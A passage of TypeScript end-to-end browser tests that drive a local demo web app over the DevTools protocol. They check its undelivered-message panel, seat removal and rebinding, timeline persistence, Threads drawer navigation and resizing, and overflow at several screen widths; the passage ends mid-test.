  it("renders Not delivered (last 24h) inside For you, folds >3 rows, and refreshes local.status when a stopped seat with queued mail is removed (#996)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && !document.getElementById("for-you-pill").hidden',
      );
      await cdp.click("#for-you-pill");
      await cdp.waitFor('document.getElementById("fy-not-delivered") !== null');

      const initial = await cdp.eval<{
        title: string;
        rowCount: number;
        targets: string[];
        whys: string[];
        firstSnippet: string;
        toggleLabel: string;
        buttonInsideRows: number;
      }>(`(() => {
        const box = document.getElementById("fy-not-delivered");
        const rows = Array.from(box.querySelectorAll(".fy-nd-row"));
        return {
          title: box.querySelector(".fy-nd-title")?.textContent ?? "",
          rowCount: rows.length,
          targets: rows.map((r) => r.querySelector(".fy-nd-target")?.textContent ?? ""),
          whys: rows.map((r) => r.querySelector(".fy-nd-why")?.textContent ?? ""),
          firstSnippet: rows[0]?.querySelector(".fy-nd-text")?.textContent ?? "",
          toggleLabel: document.getElementById("fy-nd-toggle-btn")?.textContent ?? "",
          buttonInsideRows: box.querySelectorAll(".fy-nd-row button").length,
        };
      })()`);

      assert.equal(initial.title, "In the last 24 hours, 4 messages you wrote did not get there:");
      assert.equal(initial.rowCount, 3, "default fold shows newest 3 items");
      assert.deepEqual(initial.targets, [
        "my-fleet:canary-runner",
        "team-line:deploy-bot",
        "my-fleet:bench-2",
      ]);
      assert.deepEqual(initial.whys, [
        "the seat is no more",
        "the line's rules do not allow it any more",
        "it waited too long",
      ]);
      assert.equal(
        initial.firstSnippet,
        '"Verify canary rollout metrics before promoting build 42"',
        "multiline body renders strictly as quoted single-line snippet",
      );
      assert.equal(initial.toggleLabel, "Show 1 more");
      assert.equal(initial.buttonInsideRows, 0, "no clickable dead links on undelivered targets");

      await cdp.click("#fy-nd-toggle-btn");
      await cdp.waitFor('document.querySelectorAll("#fy-not-delivered .fy-nd-row").length === 4');
      const expanded = await cdp.eval<{
        fourthTarget: string;
        fourthWhy: string;
        toggleLabel: string;
      }>(`(() => {
        const rows = Array.from(document.querySelectorAll("#fy-not-delivered .fy-nd-row"));
        return {
          fourthTarget: rows[3]?.querySelector(".fy-nd-target")?.textContent ?? "",
          fourthWhy: rows[3]?.querySelector(".fy-nd-why")?.textContent ?? "",
          toggleLabel: document.getElementById("fy-nd-toggle-btn")?.textContent ?? "",
        };
      })()`);
      assert.equal(expanded.fourthTarget, "solo-desk:sync-worker");
      assert.equal(expanded.fourthWhy, "the hub, or the other computer, did not take it");
      assert.equal(expanded.toggleLabel, "Show fewer");

      // Write a message to stopped seat `gamma` on `default` via "New message", then remove `gamma`:
      // `local.follow` does NOT push `not_delivered`, so `board.follow`'s `gone` event must trigger
      // an explicit `local.status` refresh that surfaces `default:gamma` immediately!
      await cdp.click("#fy-new-msg-btn");
      await cdp.waitFor('document.getElementById("fy-new-seat-select") !== null');
      await cdp.eval(`(() => {
        const sel = document.getElementById("fy-new-seat-select");
        const opt = Array.from(sel.options).find((o) => o.value === "default\\0gamma");
        sel.value = opt.value;
        sel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor(
        'document.querySelector("#for-you-sec .fy-new-box textarea.fy-compose-input") !== null',
      );
      await cdp.eval(`(() => {
        const ta = document.querySelector("#for-you-sec .fy-new-box textarea.fy-compose-input");
        ta.value = "Archive architecture ADR before removing gamma seat";
        ta.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.click("#for-you-sec .fy-new-box button.fy-send-btn");
      await cdp.waitFor(
        '(document.querySelector("#for-you-sec .fy-new-box .fy-sent-note")?.textContent ?? "") !== ""',
      );

      // Remove `default:gamma` via the remove-seat sheet flow (check -> confirm)
      await cdp.chooseLine("default");
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"gamma\"]') !== null",
      );
      await cdp.clickReal('#territory-graph [data-seat="gamma"]');
      await cdp.waitFor('!document.getElementById("seat-drawer").hidden');
      await cdp.click("#drawer-remove-seat-btn");
      await cdp.waitFor('document.getElementById("sf-confirm-remove-btn") !== null');
      await cdp.click("#sf-confirm-remove-btn");
      await cdp.waitFor(
        'document.getElementById("seat-form-sheet").hidden && document.getElementById("seat-drawer").hidden',
      );

      // Ensure For you is visible and verify `default:gamma` now appears at the top of Not delivered!
      await cdp.eval(`(() => {
        if (document.querySelector("#triage-dock .triage-stack") === null) {
          document.getElementById("for-you-pill").click();
        }
      })()`);
      await cdp.waitFor(
        '(document.querySelector("#fy-not-delivered .fy-nd-title")?.textContent ?? "").includes("5 messages")',
      );
      const afterRemove = await cdp.eval<{
        topTarget: string;
        topWhy: string;
        topSnippet: string;
      }>(`(() => {
        const first = document.querySelector("#fy-not-delivered .fy-nd-row");
        return {
          topTarget: first?.querySelector(".fy-nd-target")?.textContent ?? "",
          topWhy: first?.querySelector(".fy-nd-why")?.textContent ?? "",
          topSnippet: first?.querySelector(".fy-nd-text")?.textContent ?? "",
        };
      })()`);
      assert.equal(afterRemove.topTarget, "default:gamma");
      assert.equal(afterRemove.topWhy, "the seat is no more");
      assert.equal(afterRemove.topSnippet, '"Archive architecture ADR before removing gamma seat"');

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("shows was_seat reasons, copies 'join <line>:<seat>' for removed seats, and gives free left seats back with confirmation (#878)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("solo-desk");
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"frontend\"]') !== null",
      );
      await cdp.eval(`(() => {
        if (document.querySelector("#triage-dock .triage-stack") !== null) {
          document.querySelector("#triage-dock .triage-pill").click();
        }
      })()`);
      await cdp.waitFor(
        `(() => {
          if (document.querySelector("#triage-dock .triage-stack") !== null) return false;
          const n = document.querySelector('#territory-graph [data-seat="frontend"]');
          if (!n) return false;
          const r = n.getBoundingClientRect();
          if (r.width <= 0 || r.height <= 0) return false;
          const hit = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2);
          return hit?.closest?.('#territory-graph [data-seat="frontend"]') !== null;
        })()`,
      );
      await cdp.clickReal('#territory-graph [data-seat="frontend"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && document.getElementById("drawer-rebind-seat-btn") !== null',
      );
      await cdp.click("#drawer-rebind-seat-btn");
      await cdp.waitFor(
        '!document.getElementById("seat-rebind-sheet").hidden && document.querySelectorAll("#seat-rebind-sheet .sr-was-seat").length === 3',
      );

      // Verify quoted session names, all 3 was_seat action states, and zero horizontal overflow
      const wasSnapshot = await cdp.eval<{
        plainExists: boolean;
        plainHasWas: boolean;
        docsQuoted: string;
        docsSummary: string;
        hasGiveDocs: boolean;
        scratchQuoted: string;
        scratchCode: string;
        backendQuoted: string;
        backendHeld: string;
        overflowPx: number;
      }>(`(() => {
        const sheet = document.getElementById("seat-rebind-sheet");
        const row = (id) => sheet.querySelector(\`.sr-session-row[data-session-id="\${id}"]\`);
        const plain = row("sess-open-cc-plain");
        const docs = row("sess-left-docs");
        const scratch = row("sess-open-agy-2");
        const backend = row("sess-rebound-backend");
        return {
          plainExists: plain !== null,
          plainHasWas: Boolean(plain?.querySelector(".sr-was-seat")),
          docsQuoted: docs?.querySelector(".sr-session-quoted")?.textContent ?? "",
          docsSummary: docs?.querySelector(".sr-was-summary")?.textContent ?? "",
          hasGiveDocs: Boolean(docs?.querySelector('[data-give-was-seat="solo-desk:docs"]')),
          scratchQuoted: scratch?.querySelector(".sr-session-quoted")?.textContent ?? "",
          scratchCode: scratch?.querySelector(".sr-was-join-code")?.textContent ?? "",
          backendQuoted: backend?.querySelector(".sr-session-quoted")?.textContent ?? "",
          backendHeld: backend?.querySelector(".sr-was-held")?.textContent ?? "",
          overflowPx: sheet.scrollWidth - sheet.clientWidth,
        };
      })()`);
      assert.equal(wasSnapshot.plainExists, true);
      assert.equal(wasSnapshot.plainHasWas, false);
      assert.equal(wasSnapshot.docsQuoted, '"solo-desk:docs"');
      assert.match(
        wasSnapshot.docsSummary,
        /Was solo-desk:docs.*it left.*no session holds solo-desk:docs now/,
      );
      assert.equal(wasSnapshot.hasGiveDocs, true);
      assert.equal(wasSnapshot.scratchQuoted, '"solo-desk:scratch"');
      assert.equal(wasSnapshot.scratchCode, "join solo-desk:scratch");
      assert.equal(wasSnapshot.backendQuoted, '"solo-desk:backend"');
      assert.equal(wasSnapshot.backendHeld, "Another session holds solo-desk:backend now.");
      assert.ok(
        wasSnapshot.overflowPx <= 1,
        `unexpected sheet horizontal overflow: ${wasSnapshot.overflowPx}px`,
      );

      // 1. Copy "join solo-desk:scratch" for the removed seat
      await cdp.click('#seat-rebind-sheet [data-copy-was-join="join solo-desk:scratch"]');
      await cdp.waitFor(
        '(document.querySelector(\'#seat-rebind-sheet [data-copy-was-join="join solo-desk:scratch"]\')?.textContent ?? "").includes("Copied") && !document.getElementById("now-receipt").hidden',
      );
      const receiptText = await cdp.eval<string>(
        'document.getElementById("now-receipt")?.textContent ?? ""',
      );
      assert.equal(receiptText, 'Copied "join solo-desk:scratch".');

      // 2. Give free seat solo-desk:docs back to sess-left-docs with the confirmation step
      await cdp.click('#seat-rebind-sheet [data-give-was-seat="solo-desk:docs"]');
      await cdp.waitFor('document.getElementById("sr-confirm-rebind-btn") !== null');
      const confirmText = await cdp.eval<string>(
        'document.getElementById("seat-rebind-sheet")?.textContent ?? ""',
      );
      assert.ok(
        confirmText.includes("solo-desk:docs") &&
          confirmText.includes('"solo-desk:docs"') &&
          confirmText.includes("currently has no active session"),
        `expected solo-desk:docs confirmation details, got: ${confirmText}`,
      );
      await cdp.click("#sr-confirm-rebind-btn");
      await cdp.waitFor('document.getElementById("seat-rebind-sheet").hidden');

      // Re-opening Change session now shows sess-left-docs holding solo-desk:docs with no was_seat warning
      await cdp.click("#drawer-rebind-seat-btn");
      await cdp.waitFor(
        '!document.getElementById("seat-rebind-sheet").hidden && document.querySelector(\'#seat-rebind-sheet [data-disabled-session-id="sess-left-docs"]\') !== null',
      );
      const reboundRowText = await cdp.eval<string>(
        'document.querySelector(\'#seat-rebind-sheet [data-disabled-session-id="sess-left-docs"]\')?.textContent ?? ""',
      );
      assert.ok(
        reboundRowText.includes("Already seat solo-desk:docs") &&
          !reboundRowText.includes("is no longer a seat"),
        `expected sess-left-docs to hold solo-desk:docs after rebind, got: ${reboundRowText}`,
      );

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("overview island keyboard focus & 'need you' label, timeline size persistence across reloads, and narrow Threads scroll (#643, #730, #499)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && document.getElementById("line-select")?.options.length > 0',
      );

      // 1. Timeline starts collapsed by default (#917), remembers "expanded" across reload (#730),
      //    and remembers "compact" again when collapsed and reloaded.
      assert.equal(
        await cdp.eval<boolean>('document.getElementById("tl-body").hidden'),
        true,
        "timeline starts collapsed when no preference is stored",
      );
      await cdp.click("#tl-toggle-tall");
      await cdp.waitFor(
        '!document.getElementById("tl-body").hidden && document.getElementById("timeline-dock").classList.contains("is-expanded")',
      );
      await cdp.load();
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && !document.getElementById("tl-body").hidden',
      );
      assert.equal(
        await cdp.eval<boolean>(
          'document.getElementById("timeline-dock").classList.contains("is-expanded")',
        ),
        true,
        "expanded timeline preference persists across page reload",
      );
      await cdp.click("#tl-toggle-size");
      await cdp.waitFor('document.getElementById("tl-body").hidden === true');
      await cdp.load();
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && !document.getElementById("constellation-view").hidden && document.querySelector(\'#cosmos-stage [data-const-line="my-fleet"]\') !== null',
      );
      assert.equal(
        await cdp.eval<string>('document.getElementById("line-picker-label")?.textContent ?? ""'),
        "All lines",
        "reloading lands on All lines overview by default",
      );
      assert.equal(
        await cdp.eval<boolean>('document.getElementById("tl-body").hidden'),
        true,
        "collapsed timeline preference persists across page reload",
      );

      // 2. Overview islands are keyboard-focusable, reveal Jump/Edit on focus-within, say "needs you" / "need you",
      //    and activate Jump and line entry via Enter.
      // What needs you is counted from the messages, which are read after the island is there.
      await cdp.waitFor(
        '/needs? you/.test(document.querySelector(\'#cosmos-stage [data-const-line="my-fleet"]\')?.getAttribute("aria-label") ?? "")',
      );
      const islCheck = await cdp.eval<{
        tabIndex: string | null;
        ariaLabel: string;
        metaText: string;
        actionsOpacityOnFocus: string;
      }>(`(() => {
        const isl = document.querySelector('#cosmos-stage [data-const-line="my-fleet"]');
        isl.focus();
        const actions = isl.querySelector(".c-isl-actions");
        return {
          tabIndex: isl.getAttribute("tabindex"),
          ariaLabel: isl.getAttribute("aria-label") ?? "",
          metaText: isl.querySelector(".c-isl-meta")?.textContent ?? "",
          actionsOpacityOnFocus: actions ? getComputedStyle(actions).opacity : "0",
        };
      })()`);
      assert.equal(islCheck.tabIndex, "0");
      assert.ok(
        islCheck.ariaLabel.includes("need you") || islCheck.ariaLabel.includes("needs you"),
        `expected 'need(s) you' in aria-label: ${islCheck.ariaLabel}`,
      );
      assert.ok(
        islCheck.ariaLabel.includes("press Enter to open"),
        `expected Enter hint in aria-label: ${islCheck.ariaLabel}`,
      );
      assert.equal(
        /\b\d+\s+wait\b/.test(islCheck.metaText),
        false,
        `island meta must not use ambiguous 'wait': ${islCheck.metaText}`,
      );
      assert.equal(
        islCheck.actionsOpacityOnFocus,
        "1",
        "focusing an island reveals its quick action buttons",
      );

      // Pressing Enter on the island's Jump button opens Quick Jump; pressing Enter on the island opens the line.
      await cdp.eval(`(() => {
        const q = document.querySelector('#cosmos-stage [data-const-line="my-fleet"] .cc-quick-btn');
        q.focus();
        q.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true }));
      })()`);
      await cdp.waitFor('!document.getElementById("cmd-palette").hidden');
      await cdp.click("#pal-close-btn");
      await cdp.waitFor('document.getElementById("cmd-palette").hidden');

      await cdp.eval(`(() => {
        const isl = document.querySelector('#cosmos-stage [data-const-line="my-fleet"]');
        isl.focus();
        isl.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true }));
      })()`);
      await cdp.waitFor(
        'document.getElementById("constellation-view").hidden && document.getElementById("line-select").value === "my-fleet"',
      );

      // 3. Board Threads drawer: 4 entry points (Board button, Timeline, ⌘K from Ops, Seat Drawer "Threads (N)"),
      //    canvas highlight linkage, participant / "Open @<seat> details" -> #seat-drawer, Esc close,
      //    and single-column "← Threads" back navigation across 1470 / 900 / 720 / 420px with zero overflow.
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1470,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor("window.innerWidth === 1470");

      // Entry 2: Bottom timeline row opens #board-threads-drawer and highlights seats on canvas; Esc closes both.
      await cdp.click("#tl-toggle-size");
      await cdp.waitFor(
        '!document.getElementById("tl-body").hidden && document.querySelectorAll("#tl-body .tl-row").length >= 1',
      );
      await cdp.clickReal("#tl-body .tl-row");
      await cdp.waitFor(
        '!document.getElementById("board-threads-drawer").hidden && document.getElementById("board-threads-btn").getAttribute("aria-expanded") === "true" && document.querySelectorAll("#territory-graph [data-seat].is-hi").length >= 1',
      );
      await cdp.eval(
        'window.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }))',
      );
      await cdp.waitFor(
        'document.getElementById("board-threads-drawer").hidden && document.getElementById("board-threads-btn").getAttribute("aria-expanded") === "false" && document.querySelectorAll("#territory-graph [data-seat].is-hi").length === 0',
      );

      // Entry 3: ⌘K from Ops searches a thread and switches back to Board with #board-threads-drawer open.
      await cdp.click('button[data-view="dev"]');
      await cdp.waitFor('!document.getElementById("view-dev").hidden');
      await cdp.click("#quick-dispatch-btn");
      await cdp.waitFor(
        '!document.getElementById("cmd-palette").hidden && document.querySelectorAll("#pal-results .pal-res-row.is-thread button").length >= 1',
      );
      await cdp.click("#pal-results .pal-res-row.is-thread button");
      await cdp.waitFor(
        'document.getElementById("cmd-palette").hidden && !document.getElementById("view-now").hidden && !document.getElementById("board-threads-drawer").hidden',
      );

      // Clicking "Open @<seat> details" seamlessly opens #seat-drawer, and #drawer-threads-btn ("Threads (N)") jumps back!
      await cdp.waitFor(
        'document.querySelector("#composer-note button[data-open-seat-details]") !== null',
      );
      await cdp.click("#composer-note button[data-open-seat-details]");
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && document.getElementById("drawer-threads-btn") !== null',
      );
      assert.match(
        await cdp.eval<string>('document.getElementById("drawer-threads-btn")?.textContent ?? ""'),
        /^Threads \(\d+\)$/,
      );
      // Close #seat-drawer, click a participant pill inside #board-threads-drawer to re-open #seat-drawer,
      // then close #board-threads-drawer and verify Entry 4 (#drawer-threads-btn "Threads (N)") re-opens it!
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      await cdp.waitFor('document.querySelector("#participants button.who-pill.is-seat") !== null');
      await cdp.click("#participants button.who-pill.is-seat");
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && document.getElementById("drawer-threads-btn") !== null',
      );
      await cdp.eval('document.getElementById("board-threads-close").click()');
      await cdp.waitFor('document.getElementById("board-threads-drawer").hidden');
      await cdp.click("#drawer-threads-btn");
      await cdp.waitFor(
        'document.getElementById("seat-drawer").hidden && !document.getElementById("board-threads-drawer").hidden',
      );

      // Single-row status filter pills on desktop + drag resize + Expand/Restore toggle + sessionStorage reload persistence.
      const desktopPills = await cdp.eval<{ tops: number[]; pillCount: number }>(`(() => {
        const pills = Array.from(document.querySelectorAll("#tasks-status-pills .tasks-st-pill"));
        return {
          pillCount: pills.length,
          tops: pills.map((p) => Math.round(p.getBoundingClientRect().top)),
        };
      })()`);
      assert.equal(desktopPills.pillCount, 4);
      assert.equal(
        new Set(desktopPills.tops).size,
        1,
        `expected all 4 thread status pills on a single row, got tops=${JSON.stringify(desktopPills.tops)}`,
      );

      const resized = await cdp.eval<{
        beforeW: number;
        draggedW: number;
        expandedW: number;
        expandedPressed: string | null;
        expandedText: string;
        restoredW: number;
        storedPref: string | null;
      }>(`(() => {
        const drawer = document.getElementById("board-threads-drawer");
        const resizer = document.getElementById("board-threads-resizer");
        const expandBtn = document.getElementById("board-threads-expand");
        const beforeW = Math.round(drawer.getBoundingClientRect().width);
        const startX = Math.round(drawer.getBoundingClientRect().left + 2);
        resizer.dispatchEvent(new PointerEvent("pointerdown", { bubbles: true, cancelable: true, button: 0, pointerId: 7, clientX: startX }));
        resizer.dispatchEvent(new PointerEvent("pointermove", { bubbles: true, cancelable: true, pointerId: 7, clientX: startX - 96 }));
        resizer.dispatchEvent(new PointerEvent("pointerup", { bubbles: true, cancelable: true, pointerId: 7, clientX: startX - 96 }));
        const draggedW = Math.round(drawer.getBoundingClientRect().width);
        expandBtn.click();
        const expandedW = Math.round(drawer.getBoundingClientRect().width);
        const expandedPressed = expandBtn.getAttribute("aria-pressed");
        const expandedText = (expandBtn.textContent ?? "").trim();
        expandBtn.click();
        const restoredW = Math.round(drawer.getBoundingClientRect().width);
        const storedPref = sessionStorage.getItem("batolin.ui.boardThreadsWidth");
        return { beforeW, draggedW, expandedW, expandedPressed, expandedText, restoredW, storedPref };
      })()`);
      assert.ok(
        resized.draggedW >= resized.beforeW + 80,
        `expected dragging resizer left to widen drawer (before=${resized.beforeW}, dragged=${resized.draggedW})`,
      );
      assert.ok(
        resized.expandedW >= 1400,
        `expected Expand to span board width at 1470px, got ${resized.expandedW}`,
      );
      assert.equal(resized.expandedPressed, "true");
      assert.equal(resized.expandedText, "Restore");
      assert.equal(resized.restoredW, resized.draggedW);
      assert.equal(resized.storedPref, String(resized.draggedW));

      // Reload tab and confirm custom width persists from sessionStorage.
      await cdp.load();
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.click("#board-threads-btn");
      await cdp.waitFor('!document.getElementById("board-threads-drawer").hidden');
      const afterReloadW = await cdp.eval<number>(
        'Math.round(document.getElementById("board-threads-drawer").getBoundingClientRect().width)',
      );
      assert.equal(
        afterReloadW,
        resized.draggedW,
        "custom drawer width persists across tab reload",
      );

      // Verify all 4 breakpoints (1470, 900, 720, 420) have zero horizontal overflow, and <= 900px clearly distinguishes
      // "← Threads" (back to list) from "Back to board" (closes drawer back to Board).
      for (const width of [1470, 900, 720, 420]) {
        await cdp.send("Emulation.setDeviceMetricsOverride", {
          width,
          height: 800,
          deviceScaleFactor: 2,
          mobile: false,
        });
        await cdp.waitFor(`window.innerWidth === ${width}`);
        const check = await cdp.eval<{ scrollW: number; innerW: number }>(`({
          scrollW: document.documentElement.scrollWidth,
          innerW: window.innerWidth,
        })`);
        assert.ok(
          check.scrollW <= check.innerW + 1,
          `expected zero horizontal overflow at ${width}px: ${JSON.stringify(check)}`,
        );
      }
      // Ensure we are in detail pane first (reload opened drawer in list pane), or click a thread into detail pane,
      // then verify list <-> detail navigation and explicit "← Threads" vs "Back to board" labels at 420px.
      const listPaneCheck = await cdp.eval<{
        pane: string | null;
        backDisplay: string;
        closeText: string;
        closeAria: string | null;
      }>(`(() => {
        const drawer = document.getElementById("board-threads-drawer");
        if (drawer.getAttribute("data-mobile-pane") === "detail") {
          document.getElementById("board-threads-back").click();
        }
        const backBtn = document.getElementById("board-threads-back");
        const closeBtn = document.getElementById("board-threads-close");
        return {
          pane: drawer.getAttribute("data-mobile-pane"),
          backDisplay: getComputedStyle(backBtn).display,
          closeText: (closeBtn?.textContent ?? "").trim(),
          closeAria: closeBtn?.getAttribute("aria-label") ?? null,
        };
      })()`);
      assert.equal(listPaneCheck.pane, "list");
      assert.equal(listPaneCheck.backDisplay, "none");
      assert.equal(listPaneCheck.closeText, "Back to board");
      assert.equal(listPaneCheck.closeAria, "Back to board");

      // The history comes page by page after a reload, and the threads with it (#1121).
      await cdp.waitFor('document.querySelector("#tasks button.task") !== null');
      await cdp.click("#tasks button.task");
      await cdp.waitFor(
        'document.getElementById("board-threads-drawer").getAttribute("data-mobile-pane") === "detail" && getComputedStyle(document.querySelector("#board-threads-drawer .btd-list-pane")).display === "none" && getComputedStyle(document.getElementById("board-threads-back")).display !== "none"',
      );
      const detailNavCheck = await cdp.eval<{
        backText: string;
        backAria: string | null;
        closeText: string;
        backRight: number;
        closeLeft: number;
      }>(`(() => {
        const backBtn = document.getElementById("board-threads-back");
        const closeBtn = document.getElementById("board-threads-close");
        return {
          backText: (backBtn?.textContent ?? "").trim(),
          backAria: backBtn?.getAttribute("aria-label") ?? null,
          closeText: (closeBtn?.textContent ?? "").trim(),
          backRight: Math.round(backBtn.getBoundingClientRect().right),
          closeLeft: Math.round(closeBtn.getBoundingClientRect().left),
        };
      })()`);
      assert.equal(detailNavCheck.backText, "← Threads");
      assert.equal(detailNavCheck.backAria, "Back to thread list");
      assert.equal(detailNavCheck.closeText, "Back to board");
      assert.ok(
        detailNavCheck.backRight < detailNavCheck.closeLeft,
        `expected ← Threads on left and Back to board on right: ${JSON.stringify(detailNavCheck)}`,
      );
      await cdp.click("#board-threads-back");
      await cdp.waitFor(
        'document.getElementById("board-threads-drawer").getAttribute("data-mobile-pane") === "list" && !document.getElementById("board-threads-drawer").hidden',
      );

      // 3b. Issue #1119: Verify #tasks-status-pills filter headings ("All N", "Needs you N", "Active N", "Done N")
      //     never overlap or lose their numbers at the initial 1440px drawer width, at the narrowest draggable
      //     drawer width (MIN_BOARD_THREADS_WIDTH = 480px, including 2-3 digit counts), at 901px, and at 360px.
      const auditThreadsFilterHeadings = async (tag: string) => {
        const report = await cdp.eval<{
          drawerWidth: number;
          paneWidth: number;
          spareRightPx: number;
          tops: number[];
          labels: string[];
          overflowingButtons: string[];
          outsidePane: string[];
          overlaps: string[];
        }>(`(() => {
          const drawer = document.getElementById("board-threads-drawer").getBoundingClientRect();
          const pane = document.querySelector("#board-threads-drawer .btd-list-pane").getBoundingClientRect();
          const bar = document.getElementById("tasks-status-pills").getBoundingClientRect();
          const pills = Array.from(document.querySelectorAll("#tasks-status-pills .tasks-st-pill"));
          const items = pills.map((btn) => {
            const br = btn.getBoundingClientRect();
            const range = document.createRange();
            range.selectNodeContents(btn);
            const tr = range.getBoundingClientRect();
            const text = (btn.textContent ?? "").trim();
            return {
              text,
              scrollW: btn.scrollWidth,
              clientW: btn.clientWidth,
              br: { left: br.left, right: br.right, top: br.top, bottom: br.bottom, width: br.width, height: br.height },
              tr: { left: tr.left, right: tr.right, top: tr.top, bottom: tr.bottom, width: tr.width, height: tr.height },
            };
          });
          const overflowingButtons = items
            .filter(
              (it) =>
                it.br.width <= 0 ||
                it.tr.width <= 0 ||
                it.scrollW > it.clientW + 1 ||
                it.tr.left < it.br.left - 1 ||
                it.tr.right > it.br.right + 1,
            )
            .map((it) => \`\${it.text} (scrollW=\${it.scrollW}, clientW=\${it.clientW})\`);
          const outsidePane = items
            .filter(
              (it) =>
                it.br.left < pane.left - 0.5 ||
                it.br.right > pane.right + 0.5 ||
                it.br.left < drawer.left - 0.5 ||
                it.br.right > drawer.right + 0.5,
            )
            .map((it) => it.text);
          const overlaps = [];
          const rectsOverlap = (a, b) =>
            !(a.right <= b.left + 0.5 || b.right <= a.left + 0.5 || a.bottom <= b.top + 0.5 || b.bottom <= a.top + 0.5);
          for (let i = 0; i < items.length; i += 1) {
            for (let j = i + 1; j < items.length; j += 1) {
              const a = items[i];
              const b = items[j];
              if (rectsOverlap(a.br, b.br) || rectsOverlap(a.tr, b.tr)) {
                overlaps.push(\`\${a.text} <-> \${b.text}\`);
              }
            }
          }
          const maxPillRight = items.reduce((m, it) => Math.max(m, it.br.right), bar.left);
          return {
            drawerWidth: Math.round(drawer.width),
            paneWidth: Math.round(pane.width),
            spareRightPx: Math.round(bar.right - maxPillRight),
            tops: items.map((it) => Math.round(it.br.top)),
            labels: items.map((it) => it.text),
            overflowingButtons,
            outsidePane,
            overlaps,
          };
        })()`);
        assert.equal(report.labels.length, 4, `${tag}: expected 4 filter headings`);
        for (const expectedPrefix of ["All ", "Needs you ", "Active ", "Done "]) {
          assert.ok(
            report.labels.some((l) => l.startsWith(expectedPrefix) && /\d+$/.test(l)),
            `${tag}: missing heading or count for ${expectedPrefix} in ${JSON.stringify(report.labels)}`,
          );
        }
        assert.deepEqual(
          report.overflowingButtons,
          [],
          `${tag}: button text overflowed box: ${JSON.stringify(report)}`,
        );
        assert.deepEqual(
          report.outsidePane,
          [],
          `${tag}: headings escaped pane/drawer bounds: ${JSON.stringify(report)}`,
        );
        assert.deepEqual(
          report.overlaps,
          [],
          `${tag}: headings overlapped: ${JSON.stringify(report)}`,
        );
        return report;
      };

      // First width in a 1440px window (reload after clearing saved width preference so in-memory
      // `page.boardThreadsWidth` resets to `null` instead of re-applying 756px on live WebSocket redraws)
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor("window.innerWidth === 1440");
      await cdp.eval(`(() => {
        sessionStorage.removeItem("batolin.ui.boardThreadsWidth");
        sessionStorage.removeItem("batolin.ui.boardThreadsExpanded");
      })()`);
      await cdp.load();
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor('document.querySelectorAll("#territory-graph [data-seat]").length >= 1');
      await cdp.click("#board-threads-btn");
      await cdp.waitFor(
        '!document.getElementById("board-threads-drawer").hidden && document.querySelectorAll("#tasks-status-pills .tasks-st-pill").length === 4',
      );
      const firstWidthReport = await auditThreadsFilterHeadings("1440px-first-width");
      assert.ok(
        firstWidthReport.drawerWidth >= 640 && firstWidthReport.drawerWidth <= 660,
        `expected initial 1440px drawer width ~648px, got ${firstWidthReport.drawerWidth}`,
      );
      assert.equal(
        new Set(firstWidthReport.tops).size,
        1,
        `expected all 4 filter headings on a single row at 1440px initial width: ${JSON.stringify(firstWidthReport)}`,
      );
      assert.ok(
        firstWidthReport.spareRightPx >= 18,
        `expected >= 18px horizontal headroom at 1440px initial width for wider Linux fonts, got ${firstWidthReport.spareRightPx}px`,
      );
      // Verify Linux wide-font resilience (Verdana / DejaVu Sans ~15-18% wider than SF Pro) still fits on 1 row at 1440px
      // inside a single synchronous CSSOM pass (zero `<style>` tags under strict `style-src 'self'` CSP, zero live-redraw race)
      const wideFontTops = await cdp.eval<{ tops: number[]; spareRightPx: number }>(`(() => {
        const bar = document.getElementById("tasks-status-pills").getBoundingClientRect();
        const pills = Array.from(document.querySelectorAll("#tasks-status-pills .tasks-st-pill"));
        for (const p of pills) {
          p.style.fontFamily = 'Verdana, "DejaVu Sans", sans-serif';
        }
        const rects = pills.map((p) => p.getBoundingClientRect());
        const tops = rects.map((r) => Math.round(r.top));
        const spareRightPx = Math.round(bar.right - rects.reduce((m, r) => Math.max(m, r.right), bar.left));
        for (const p of pills) {
          p.style.removeProperty("font-family");
        }
        return { tops, spareRightPx };
      })()`);
